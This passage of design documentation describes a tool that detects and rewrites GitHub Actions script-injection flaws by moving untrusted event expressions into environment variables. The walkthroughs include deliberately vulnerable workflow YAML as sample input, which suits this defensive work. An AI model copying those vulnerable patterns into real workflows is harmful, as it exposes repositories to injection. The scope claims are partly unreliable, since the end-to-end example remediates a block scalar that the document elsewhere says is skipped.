* **Error Boundaries**: A global `ErrorBoundary` component wraps the entire application to catch and display rendering errors gracefully.
* **Provider Pattern**: Query caching (`QueryProvider`), theming (`ThemeProvider`), and routing (`RouterProvider`) are isolated in dedicated provider components.
* **State Management**: `Zustand` is used for client-side state (theme preferences, UI state) while `React Query` manages server-side state (API responses, caching, and automatic refetching).

---

## 11. Detailed Execution Walkthrough

To understand the coordination of the stages, trace a workflow containing a single job, a single step, and one vulnerable run command:

### 1. Ingestion
The user passes the following workflow bytes to `remediate_file(path)`:
```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "User message: ${{ github.event.issue.body }}"
```
Stage 1 (`ingest`) validates that the file is under 2 MB, computes the SHA-256 hash, detects the `\n` line ending, and parses the text into a `CommentedMap` using `ruamel.yaml`.

### 2. Concrete Syntax Tree Build
Stage 2 (`build_cst`) maps the `CommentedMap` into a lossless `YamlDocument` object. The `run` scalar is represented as a `YamlScalar` node with a `SourceSpan` recording line index `5`.

### 3. Semantic Reconstruction
Stage 3 (`build_semantic_model`) parses the CST. It identifies the `build` job and its first step. The step's `run` scalar is parsed by the balanced brace expression scanner, extracting an `ExpressionSite` object with `expression_text` set to `"${{ github.event.issue.body }}"` and `start_offset=21`.

### 4. Metadata Mapping
Stage 4 (`MetadataWrapper`) resolves structural metadata:
* `PositionProvider`: Maps path segments `("jobs", "build", "steps", "0", "run")`.
* `ScopeProvider`: Identifies that the step environment scope is empty.
* `ShellProvider`: Resolves the default shell as `bash` (inherited from the `ubuntu-latest` runner).
* `ExpressionProvider`: Registers the expression ID as `jobs.build.steps.0.run.exprs.0`.

### 5. Security Analysis
Stage 5 (`analyze_workflow`) runs the security check:
* It parses the expression path `github.event.issue.body`.
* It detects the `github.event.` prefix and classifies it as `UNTRUSTED` (tainted).
* It checks the shell capabilities for `bash` (which allows environment variable assignments and references).
* Since the expression is unquoted and untrusted, it classifies the site as `AnalysisDecision.REMEDIATE` and issues security warning `ANA004`.

### 6. Mutation Planning
Stage 6 (`MutationPlanner`) checks the analysis results:
* It generates a safe, POSIX-compliant environment variable name for the expression: `GITHUB_EVENT_ISSUE_BODY`.
* It creates a `StepMutation` containing:
  * An `EnvVarEntry` mapping `GITHUB_EVENT_ISSUE_BODY` to the expression text.
  * A `SiteReplacement` substituting characters at offsets `21:52` with `$GITHUB_EVENT_ISSUE_BODY`.

### 7. Transformation and Serialization
Stage 7 (`CSTTransformer`) modifies the step node using CoW:
* It constructs a new `run` `YamlScalar` with the value `echo "User message: $GITHUB_EVENT_ISSUE_BODY"`.
* It inserts a new `env` `YamlKeyValue` block mapping `GITHUB_EVENT_ISSUE_BODY` to `"${{ github.event.issue.body }}"`.
* It recreates the step mapping, the jobs sequence, and the root document, while sharing unchanged siblings.
* `serialize_document` deep-copies the original `ruamel` root, synchronizes the modified nodes, detects layout indents, restores blank lines, and outputs the final bytes:
```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - env:
          GITHUB_EVENT_ISSUE_BODY: ${{ github.event.issue.body }}
        run: echo "User message: $GITHUB_EVENT_ISSUE_BODY"
```

### 8. Verification and Certification
Stage 8 (`verify_output`) runs the verification passes:
* **SyntaxPass**: Validates that the generated bytes parse successfully under Stage 1 rules.
* **SemanticPass**: Compares the original and remediated structures, confirming that no settings were altered.
* **FormatPass**: Confirms that comments and line endings were preserved.
* **SecurityPass**: Confirms that no active `REMEDIATE` decisions exist in the patched output step.
* **InvariantPass**: Checks that running the remediator on the output results in no changes (Idempotence) and verifies Copy-on-Write boundaries.
* If all passes pass, a `VerificationReport` with decision `PASS` is returned, and the safe workflow is certified.

---

## 12. Security Model and Remediation Scope

### Classification Vocabulary
The security model categorizes GHA expression paths into four trust levels:
1. **Trusted Contexts**: Safe variables that cannot be modified by external users (e.g., `github.repository`, `github.workflow`, `github.sha`, `github.run_id`, `secrets.*`, `vars.*`, `runner.*`).
2. **Untrusted Contexts**: Contexts populated by external, untrusted input (e.g., `github.event.issue.title`, `github.event.pull_request.body`, `github.head_ref`, `github.base_ref`, `inputs.*`, `matrix.*`).
3. **Mixed Contexts**: Expressions combining trusted and untrusted variables (e.g., `github.sha + '-' + github.event.issue.title`). These are treated as `UNTRUSTED`.
4. **Unknown Contexts**: Contexts that cannot be analyzed deterministically (e.g., custom `needs.<job_id>.outputs.<output_id>` or dynamic object structures). These trigger a compiler warning (`ANA001`) and result in a bailout to prevent security gaps.

### Taint Propagation Engine
Taint tracking checks step-level, job-level, and workflow-level environment tables. If a variable is assigned an untrusted expression value, the variable is flagged as tainted:
```yaml
env:
  VULN_VAR: ${{ github.event.issue.title }} # Tainted
steps:
  - run: echo "Value is ${{ env.VULN_VAR }}" # Tainted context path, remediated
```
This is handled recursively by `classify_env_variable`.

### Remediation Scope (What Version 1.1 Does and Does NOT Remediate)

To prevent breaking workflow execution, Version 1.1 intentionally restricts its remediation scope:

| Target Context | Remediation Action | Technical Reason |
| :--- | :--- | :--- |
| **Plain Scalar Expressions** | **PATCHED** | Safe to remediate; expression is swapped for a step env variable. |
| **Single-Quoted Expressions** | **SKIPPED** | Evaluated as a literal string by the shell, preventing execution. |
| **Already Remediated Env** | **SKIPPED** | The expression is already bound to an env variable, requiring no action. |
| **Block Scalars (`|`, `>`)** | **BAILED** | Complex multi-line formatting is out of scope for V1.1. |
| **Composite Actions** | **BAILED** | Multi-file nested step structures are out of scope for V1.1. |
| **Unsupported Shells** | **BAILED** | Shells other than `bash`, `sh`, `pwsh`, or `powershell` are rejected. |
| **Unsupported Runners** | **BAILED** | Runner configurations that lack a standard default shell are rejected. |
| **Command Injection Sinks** | **BAILED** | Expressions inside script command expansions (e.g. `$(...)`, `` `...` ``) or shell evaluation statements (`eval`) are rejected. |
| **Dynamic Script Generation** | **BAILED** | Multi-stage dynamic command strings are out of scope for V1.1. |
| **Name Collisions** | **BAILED** | If variable name conflicts cannot be resolved after generating suffix hashes, the compiler bails to avoid overwriting values. |

---

## 13. Verification Framework (Stage 8 Specification)

Stage 8 acts as a separate certification layer that runs outside the main compiler pipeline to verify the serialized output. It prevents compiler bugs or CST corruption from silently introducing regressions.

### Verification Passes

```mermaid
graph TD
    VC[VerificationContext] --> P1[Pass 1: SyntaxPass]
    P1 --> P2[Pass 2: SemanticPass]
    P2 --> P3[Pass 3: FormatPass]
    P3 --> P4[Pass 4: SecurityPass]
    P4 --> P5[Pass 5: InvariantPass]
    P5 --> VR[VerificationReport]
```

* **Pass 1: SyntaxPass (Syntax and Parse Integrity)**
  * Evaluates if the output bytes are valid YAML.
  * Re-parses the output using Stage 1 constraints to confirm syntax validity.
  * *Diagnostics*: `VER001`. *Invariants*: `INV-LINE`.
* **Pass 2: SemanticPass (Semantic Isomorphism)**
  * Verifies that the workflow semantics are preserved.
  * Confirms that settings like triggers, names, jobs, permissions, and step configurations are identical.
  * Reconstructs the output run command to confirm that the changes match the planned patch.
  * *Diagnostics*: `VER002`. *Invariants*: `INV-SEME`.
* **Pass 3: FormatPass (Layout and Spacing Preservation)**
  * Verifies that comments and line endings are preserved.
  * Checks for comment loss and confirms that anchors, aliases, and merge keys are intact.
  * *Diagnostics*: `VER004`, `VER005`, `VER006`. *Invariants*: `INV-LINE`, `INV-COMM`.
* **Pass 4: SecurityPass (Security Classification)**
  * Runs Stage 5 security analysis on the output to confirm it is secure.
  * Verifies that no patched steps contain remaining `REMEDIATE` decisions.
  * Confirms that steps requiring a `BAILOUT` were not silently marked safe.
  * *Diagnostics*: `VER003`. *Invariants*: `INV-SECR`.
* **Pass 5: InvariantPass (Compiler Boundaries and Invariants)**
  * Verifies that consecutive remediation runs produce identical output (Idempotence).
  * Confirms that repeated runs on the same input yield the same byte layout (Determinism).
  * Verifies structural sharing and Copy-on-Write behavior.
  * *Diagnostics*: `VER007`, `VER008`, `VER009`, `VER010`, `VER011`. *Invariants*: `INV-COW`, `INV-NODE`, `INV-BYTE`, `INV-IDEM`, `INV-DET`.

### Diagnostic Codes Reference (`VER001`-`VER012`)

| Code | Severity | Description | Triggering Condition |
| :--- | :--- | :--- | :--- |
| **VER001** | FAIL | Parse failure | The generated output YAML is syntactically invalid or empty. |
| **VER002** | FAIL | Semantic mismatch | Global trigger, job steps, or step settings differ from the original. |
| **VER003** | FAIL | Security failure | A patched step contains remaining vulnerabilities or a bailout was skipped. |
| **VER004** | FAIL | Formatting failure | Formatting changes (such as modified indents or altered anchors) detected in untouched sections. |
| **VER005** | WARNING | Comment loss | Comments were modified or dropped in the output. |
| **VER006** | WARNING | Line ending change | The dominant line-ending convention (LF vs CRLF) was not preserved. |
| **VER007** | FAIL | CoW violation | A mutated CST node shares its python object identity with the original node. |
| **VER008** | FAIL | Structural sharing failure | An untouched sibling node did not preserve its python object identity. |
| **VER009** | FAIL | Idempotence failure | Re-running the remediator on the output modified its contents. |
| **VER010** | FAIL | Determinism failure | Repeated runs on identical files generated divergent bytes. |
| **VER011** | FAIL | Unexpected mutation | A node was modified outside the planned patch scope. |
| **VER012** | FAIL | Internal verifier error | Stage 8 encountered an unhandled exception during verification. |

---

## 14. Testing Strategy

The test suite covers both unit and integration verification across the core compiler and the backend API.

### Compiler Test Categories

* **Parser Tests**: Validate Stage 1 ingestion limits, encoding validation, and YAML bomb protections.
* **CST Structural Tests**: Validate Stage 2 node creation, structural equality checks, and copy-on-write transformations.
* **Semantic Builder Tests**: Validate semantic mapping correctness and checking of structural diagnostics GHA001-GHA010.
* **Metadata Provider Tests**: Verify step scopes, position spans, default shells, and duplicate expression tracking.
* **Security Analyzer Tests**: Verify expression trust classification, taint propagation, shell checks, and security warnings ANA001-ANA005.
* **Planner and Transformer Tests**: Verify that mutation plans generate safe environment variable names and resolve naming collisions.
* **Serializer Tests**: Verify that formatting, line endings, comments, and spacing are preserved.
* **Verification Tests**: Verify that Stage 8 detects syntax mismatches, comment drift, structural changes, and security regressions.
* **Edge Case and Regression Tests**: Test edge cases (such as merge keys, CRLF line endings, and duplicate expressions) to prevent regression.
* **Massive Workflow Tests**: Test the pipeline on large, real-world GitHub Action workflows to ensure performance and correctness.
* **Block Scalar Chomping Tests**: Verify correct handling of block scalar variants (strip, clip, keep).

### Backend API Test Categories

* **Health and Version Tests**: Verify system health and version endpoint responses.
* **Analyze Tests**: Verify the `/analyze` endpoint returns correct diagnostics and decision classifications.
* **Remediate Tests**: Verify the `/remediate` endpoint returns valid diff summaries and remediated YAML.
* **Verify Tests**: Verify the `/verify` endpoint compares original and remediated YAML correctly.
* **Pipeline Tests**: Verify the `/pipeline` endpoint returns stage-by-stage execution details.
* **Validation Tests**: Verify request validation error handling for malformed payloads.
* **Error Tests**: Verify structured error responses for compiler failures and edge cases.

---

## 15. Current Status (Version 1.1)

### Implemented Capabilities
* **Stage 1-8 Core Pipeline**: Fully implemented and certified.
* **Lossless Serializer**: Fully functional; preserves line endings, indents, and comments.
* **Verification Framework**: Complete with all five verification passes (Syntax, Semantic, Format, Security, Invariant) and shared verification utilities.
* **Deterministic Classifier**: Implements taint tracking and runner/shell capability checks.
* **POSIX-safe Naming Engine**: Implements name collision resolution with hash suffixes.
* **FastAPI Backend**: Production-grade REST API with four compiler endpoints (`/analyze`, `/remediate`, `/verify`, `/pipeline`), plus system endpoints (`/health`, `/version`).
* **Service Abstraction Layer**: Abstract `CompilerService` interface with `RealCompilerService` adapter pattern for clean separation of API routing from compiler logic.
* **Request/Response Schemas**: Full Pydantic schema coverage with dual snake_case/camelCase field support for frontend compatibility.
* **Middleware Stack**: Request ID tracking, execution timing, CORS, GZip compression, and structured logging.
* **Error Handling Framework**: Structured error responses with typed error codes for compiler failures, validation errors, and unhandled exceptions.
* **React Frontend Dashboard**: Vite-powered SPA with 8 pages (Dashboard, Analyze, Remediate, Pipeline, Certification, Reports, Docs, Settings).
* **Frontend State Management**: TanStack React Query for server state, Zustand for client state, React Router for lazy-loaded routing.
* **OpenAPI Specification**: Auto-generated OpenAPI schema at `/docs` and `/redoc`.

### Deprecated Components
* **Legacy Pipeline Modules**: The modules `cst_auto_remediator.mutate`, `cst_auto_remediator.traverse`, `cst_auto_remediator.classify`, and `cst_auto_remediator.validate` are deprecated and will be removed in a future release. They are preserved only for backward compatibility. The `mutate.py` module emits a `DeprecationWarning` on import.

### Not Implemented (Out of Scope for Version 1.1)
* Deep traversal of composite actions (`uses:` referencing local folders).
* Automated remediation of block scalar scripts (`run: |` or `run: >`).
* Automatic quoting conversion (e.g., converting single quotes to double quotes).
* Obfuscated sink analysis (such as dynamic commands generated at runtime via shell redirects).
* GitHub App automated PR patching.
* Docker containerization.

---

## 16. Known Limitations

* **Multi-Document YAML Files**: Version 1.1 assumes a single YAML document per file. Files containing multiple documents separated by `---` are not supported.
* **Composite Action Deep Verification**: The compiler checks only workflow files. Steps defined within external composite actions are not resolved.
* **Future GHA Syntax Additions**: The semantic model represents the current GitHub Actions schema. Future syntax additions may require updates to the semantic builder.
* **Block Scalar Formatting**: Block scalars are skipped because editing multi-line shell scripts while preserving spacing is complex.
* **Nested Shell Script Transformations**: The rewriter replaces simple expressions but does not parse or update nested shell syntax (such as variables referenced within nested `awk` or `perl` scripts).
* **Verification CoW/Node Checks via API**: The `/verify` endpoint's fallback path (when the user provides independently generated YAML) will fail CoW/node reference sharing checks (`INV-NODE`) because the nodes are parsed separately and cannot share Python object identity. The endpoint mitigates this by attempting to re-run the compiler first and comparing output.

---

## 17. Future Roadmap

### Version 1.2: Production Hardening
* **Docker Image**: Containerize the backend and frontend for deployment.
* **CI/CD Pipeline**: Automated testing and deployment workflows.
* **Rate Limiting**: Protect API endpoints from abuse.
* **Authentication**: API key or OAuth-based access control.

### Version 2: Compiler Research Extensions
* **Block Scalar Parser**: Parse and remediate block scalar shell scripts.
* **Composite Action Support**: Traverse and patch steps in local composite actions.
* **Automatic Quote Flipping**: Convert single-quoted strings containing expressions to double-quoted strings for variable evaluation.

### Version 3: Developer Tooling and Cloud Integration
* **GitHub App**: Implement automated Pull Request patches and safety checks.
* **VS Code Extension**: Real-time editor warnings and quick-fix actions.
* **Enterprise Cloud Deployment**: Scale backend workers to scan and patch repositories across organization accounts.

---

## 18. Research Contributions

The CST Auto-Remediator introduces seven core contributions to security research:

1. **Deterministic Remediation**: Replaces heuristics with deterministic, CST-level transformations.
2. **Lossless Format Preservation**: Demonstrates that security patches can be applied without altering formatting.
3. **8-Stage Compiler Architecture**: Adapts compiler design principles to security remediation.
4. **External Verification**: Separates compilation from verification, providing independent certification of correctness.
5. **Copy-on-Write CST**: Uses immutable Green trees to apply safe, layout-preserving modifications.
6. **Security Certification**: Introduces a framework that verifies safety properties after serialization.
7. **Semantic Preservation**: Ensures that non-security-related settings are not modified.

---

## 19. Contribution Guide

To maintain code quality, contributors must adhere to the following rules:

### Stage Decoupling Rules
* Stage boundaries must be respected. Never import downstream modules from upstream packages (e.g. `yaml_cst` must never import `gha_analysis` or `gha_transform`).
* Never run network requests, access databases, or write to the file system within a compiler stage. Stages must remain pure, in-memory transformations.
* Keep CST and Semantic nodes pure and syntax-focused. Never add analysis state fields (e.g. `classification`, `remediated`, `bailout_reason`) to `YamlNode` or `Step` classes. Map these properties in metadata providers or analysis registries instead.

### Backend Rules
* API routes must remain thin wrappers. All business logic belongs in `CompilerService` implementations.
* All compiler execution must be stateless. Temporary files must be created and cleaned up within request scope.
* Pydantic schemas must support both `snake_case` and `camelCase` field names for frontend compatibility.

### Coding Conventions
* All compiler changes must preserve idempotency.
* Write comprehensive unit tests for any new features under the `tests/` directory (compiler) or `backend/tests/` directory (API).
* Run the compiler test suite before submitting changes:
```powershell
.venv\Scripts\pytest tests/
```
* Run the backend test suite:
```powershell
cd backend && python -m pytest tests/
```

---

## 20. Glossary

* **Abstract Syntax Tree (AST)**: A tree representation of code structure that omits formatting details like whitespace, comments, and delimiters.
* **Concrete Syntax Tree (CST)**: A lossless tree representation that preserves every character of the source code, including formatting.
* **Green Tree**: An immutable, parent-free syntax tree containing all formatting details, suitable for structural sharing.
* **Red Tree**: A mutable syntax tree that includes parent pointers and absolute source offsets, constructed on top of a Green Tree.
* **Copy-on-Write (CoW)**: An optimization where modified nodes are duplicated while unmodified siblings are shared.
* **Structural Sharing**: Sharing unmodified subtrees by reference between different versions of a data structure.
* **Taint Analysis**: A security analysis technique that tracks the flow of untrusted input to sensitive command sinks.
* **Semantic Model**: A model representing GHA workflow concepts (Jobs, Steps, Runs) constructed from raw syntax nodes.
* **Metadata Wrapper**: An external registry that maps properties to CST/Semantic nodes without modifying the nodes.
* **Verification Pass**: A check that evaluates the output document against syntax, semantic, or formatting invariants.
* **Idempotence**: A property where applying an operation multiple times yields the same result.
* **Determinism**: A property where an operation always produces the identical output for a given input.
* **GitHub Actions Expression**: Syntax denoted by `${{ ... }}` evaluated dynamically by the runner.
* **YAML Scalar Styles**: Formatting styles for text values, including `PLAIN`, `SINGLE_QUOTED`, `DOUBLE_QUOTED`, `FOLDED`, and `LITERAL`.
* **CompilerService**: The abstract interface defining the four operations exposed by the backend API.
* **RealCompilerService**: The concrete adapter that bridges between API requests and the core compiler pipeline.
* **DiagnosticEntry**: A structured API response object representing a single expression classification result with line/column coordinates.
* **PipelineResponse**: The complete Stage 1-8 execution report returned by the `/pipeline` endpoint.

---

## 21. Comprehensive End-to-End Execution Example

This section traces a complete transformation of a workflow YAML containing two distinct vulnerabilities.

### 21.1 Input Workflow
```yaml
# Workflow to build and announce releases
name: Release Announcer
on:
  issues:
    types: [opened]

jobs:
  notify:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout
        uses: actions/checkout@v4

      - name: Alert Issue Details
        run: |
          echo "Title: ${{ github.event.issue.title }}"
          echo "Author: ${{ github.event.issue.user.login }}"
```

### 21.2 Stage 1: Ingest & Parse
* **Operation**: Ingests bytes, verifies they are within the 2 MB limit, and parses using `ruamel.yaml`.
* **Output**: `ruamel.yaml` parsed document model mapping the structure. Dominant line endings detected as `\n`.

### 21.3 Stage 2: Concrete Syntax Tree
* **Operation**: Recursively wraps the `ruamel.yaml` object into typed CST nodes.
* **Output**: A lossless `YamlDocument` representing the parsed nodes. The second step's script is captured as a `YamlScalar` at line 17 with style `LITERAL`.

### 21.4 Stage 3: Semantic Reconstruction
* **Operation**: Analyzes the CST structure and builds GHA nodes.
* **Output**: `SemanticBuildResult` containing a `Workflow` node mapping the `notify` job and its two steps. For Step 1 (`Alert Issue Details`), the balanced brace scanner extracts two `ExpressionSite` instances from the `run` command script scalar:
  * **Site 1**: `${{ github.event.issue.title }}` (start_offset=18, end_offset=48)
  * **Site 2**: `${{ github.event.issue.user.login }}` (start_offset=67, end_offset=102)

### 21.5 Stage 4: Metadata Separation
* **Operation**: Resolves context metadata and registers findings by node IDs.
* **Output**: `MetadataWrapper` caching:
  * **PositionMetadata**: Links Site 1 and Site 2 to step `1` run node.
  * **ScopeMetadata**: Maps step scope (inherits workflow global variables).
  * **ShellMetadata**: Resolves `bash` shell with standard execution capabilities.
  * **ExpressionMetadata**: Assigns stable path IDs:
    * Site 1 ID: `jobs.notify.steps.1.run.exprs.0`
    * Site 2 ID: `jobs.notify.steps.1.run.exprs.1`

### 21.6 Stage 5: Security Analysis
* **Operation**: Analyzes expression taints.
* **Output**: `SecurityAnalysisResult` containing:
  * **Site 1**: Paths starting with `github.event.issue.title` are classified as `UNTRUSTED`. Since the runner shell is `bash` and the sink is a plain run command, the decision is `AnalysisDecision.REMEDIATE` (triggers diagnostic `ANA004`).
  * **Site 2**: Paths starting with `github.event.issue.user.login` are classified as `UNTRUSTED` (triggers diagnostic `ANA004`).

### 21.7 Stage 6: Mutation Planning
* **Operation**: Resolves names and generates replacements.
* **Output**: `MutationPlan` containing a `StepMutation` for step `1` with:
  * **EnvVarEntry 1**: `GITHUB_EVENT_ISSUE_TITLE` mapped to `${{ github.event.issue.title }}`
  * **EnvVarEntry 2**: `GITHUB_EVENT_ISSUE_USER_LOGIN` mapped to `${{ github.event.issue.user.login }}`
  * **SiteReplacement 1**: Replaces Site 1 with `$GITHUB_EVENT_ISSUE_TITLE`.
  * **SiteReplacement 2**: Replaces Site 2 with `$GITHUB_EVENT_ISSUE_USER_LOGIN`.

### 21.8 Stage 7: Format-Preserving Transformation
* **Operation**: Rebuilds the CST via CoW, copies `ruamel.yaml` elements, and serializes the tree back to bytes.
* **Output**: Safe workflow output bytes. Spaces, blank lines, and original comments are preserved.

### 21.9 Stage 8: Verification & Certification
* **Operation**: Feeds `VerificationContext` to verification passes.
* **Output**:
  * **SyntaxPass**: `PASS` (valid syntax).
  * **SemanticPass**: `PASS` (settings isomorphic, run edits correspond to mutations).
  * **FormatPass**: `PASS` (comment headers, spacing, and trailing newlines match original).
  * **SecurityPass**: `PASS` (unremediated targets remaining: 0).
  * **InvariantPass**: `PASS` (idempotence, determinism, and CoW structures certified).
  * **Decision**: `VerificationDecision.PASS`.

### 21.10 Output Workflow
```yaml
# Workflow to build and announce releases
name: Release Announcer
on:
  issues:
    types: [opened]

jobs:
  notify:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout
        uses: actions/checkout@v4

      - name: Alert Issue Details
        env:
          GITHUB_EVENT_ISSUE_TITLE: ${{ github.event.issue.title }}
          GITHUB_EVENT_ISSUE_USER_LOGIN: ${{ github.event.issue.user.login }}
        run: |
          echo "Title: $GITHUB_EVENT_ISSUE_TITLE"
          echo "Author: $GITHUB_EVENT_ISSUE_USER_LOGIN"
```

---

## Appendix A: Architecture Decision Records (ADRs)

### ADR 001: Concrete Syntax Tree (CST) vs. Abstract Syntax Tree (AST)
* **Context**: Rebuilding workflows requires parsing YAML and modifying command strings. An AST model omits layout details, which would cause the serializer to lose comments and formatting.
* **Decision**: We use a Concrete Syntax Tree (CST) to represent the YAML structure. This preserves 100% of formatting details across modifications.
* **Consequences**: Tree modification requires Copy-on-Write traversal to rebuild paths, but formatting remains intact.

### ADR 002: Selection of `ruamel.yaml` as the Parsing Engine
* **Context**: The parser must load YAML in a round-trip mode that preserves comment nodes, quoting styles, and map keys.
* **Decision**: We use `ruamel.yaml` in round-trip mode (`rt`). It tracks comments, quote styles, and block styles, and supports updating and dumping structured trees.
* **Consequences**: `ruamel.yaml` is slow and complex, but it is the most reliable Python library for format-preserving round-trip parsing.

### ADR 003: Immutable Dataclasses for Green CST Nodes
* **Context**: Modifying a syntax tree during compiler passes can introduce side effects if nodes are mutable.
* **Decision**: We define CST nodes as immutable dataclasses (`frozen=True`).
* **Consequences**: Modifying a node requires returning a new instance via `replace`. This prevents modification side effects and allows structural sharing.

### ADR 004: Decoupling Stage 8 Verification
* **Context**: Bugs in the compiler or serializer could produce malformed or invalid YAML output.
* **Decision**: We implement Stage 8 as a separate verification layer. It treats the output as untrusted and re-parses and validates it independently.
* **Consequences**: Simplifies testing and guarantees that generated output is valid, semantically isomorphic, and secure.

### ADR 005: Decoupling Network Operations
* **Context**: Future REST APIs and integrations will require network access (e.g. fetching workflows from GitHub APIs).
* **Decision**: We exclude network and database operations from the core compiler. These are handled by the FastAPI application layer in the `backend/` directory.
* **Consequences**: Keeps the compiler decoupled, testable, and safe to run in isolated environments.

### ADR 006: Abstract Service / Concrete Adapter Pattern for Backend
* **Context**: The backend API needs to invoke the compiler pipeline but should not be tightly coupled to its implementation details.
* **Decision**: We define an abstract `CompilerService` interface with four operations (`analyze`, `remediate`, `verify`, `pipeline`) and implement it in `RealCompilerService`. API routes depend only on the abstract interface via dependency injection.
* **Consequences**: Enables testing with mock services, supports future service implementations (e.g., cached, batched, or remote), and maintains clean separation between routing and business logic.

### ADR 007: Stateless Request Execution
* **Context**: The compiler pipeline operates on individual workflow files. Maintaining server-side state between requests adds complexity and failure modes.
* **Decision**: Every API request creates a temporary file, executes the pipeline, and returns results. No state is retained between requests.
* **Consequences**: Simplifies deployment (any instance can handle any request), eliminates session management, and ensures deterministic behavior. The tradeoff is that repeated analysis of the same file requires re-execution, which is acceptable given sub-second pipeline performance.

### ADR 008: Dual-Format API Schemas
* **Context**: The Python backend uses `snake_case` conventions while the TypeScript frontend expects `camelCase` JSON fields.
* **Decision**: Pydantic schemas include both `snake_case` and `camelCase` field versions. A `CamelCaseModel` base class provides automatic aliasing for request parsing.
* **Consequences**: Both Python and TypeScript codebases can use their native naming conventions without manual field mapping.
